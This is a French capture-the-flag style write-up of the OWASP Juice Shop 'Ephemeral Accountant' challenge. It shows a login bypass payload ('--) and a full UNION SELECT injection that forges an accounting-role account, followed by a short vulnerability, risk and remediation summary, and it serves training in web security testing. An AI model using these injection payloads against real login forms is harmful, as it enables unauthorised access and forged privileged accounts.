# Ephemeral Accountant

## 1) Méthodologie :

### Etapes suivies :

1- Aller sur la page de login:

![login page](images/login_page.png)

2- Ensuite, ouvrez BurpSuite pour récupérer la requête POST envoyer quand un utilisateur se connecte:

![post request](images/ephemeral_accountant_post_request.png)

3- On sait que le champ d'email sur la page de login est vulnérable aux injections SQL car quand on se connecte on peut faire ça:
```txt
jim@juice-sh.op'--
```
et mettre un mot de passe au hasard et ça nous connectera.

4- Donc ici, on se dit que c'est forcément avec une requête SQL que l'on va réussir ce challenge.

5- On tente cette requête qui va nous dire que l'username est l'email du compte qui n'existe pas et qu'on veut rajouter:
```sql
' UNION SELECT * FROM (SELECT 20 AS `id`, 'acc0unt4nt@juice-sh.op' AS `username`, 'acc0unt4nt@juice-sh.op' AS `email`, 'tese' AS `password`, 'accounting' AS `role`, '123' AS `deluxeToken`, '0.0.0.0' AS `lastLoginIp`, '/assets/public/images/uploads/default.svg' AS `profileImage`, '' AS `totpSecret`, 1 AS `isActive`, 11111111 AS `createdAt`, 111111 AS `updatedAt`, NULL AS `deletedAt`) AS tmp WHERE '1'='1';--
```

6- Cette requête nous dis qu'on rentre l'user avec comme adresse mail "acc0unt4nt@juice-sh.op", ensuite on a mis des valeurs un peu au hasard pour les autres champs car il faut obligatoirement les remplir.

7- On obtient ça comme réponse qui nous montre que la requête a bien réussi:

![response request](images/ephemeral_accountant_response_request.png)

8- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- BurpSuite, SQL

## 2) Vulnerabilities :

### Name :

- Injection SQL (CWE-89)

### Composants affectés :

- Système d'authentification

### Criticité :

- Critique

## 3) Risques :

Cette vulnérabilité permet un contrôle totale sur l'authentification de l'application

Les impacts possiblent incluent :

- Création de comptes arbitraires avec des rôles spéciaux

## 4) Actions :

- Ne pas concatener les entrées utilisateurs qui permettent d'injecter des requêtes SQL
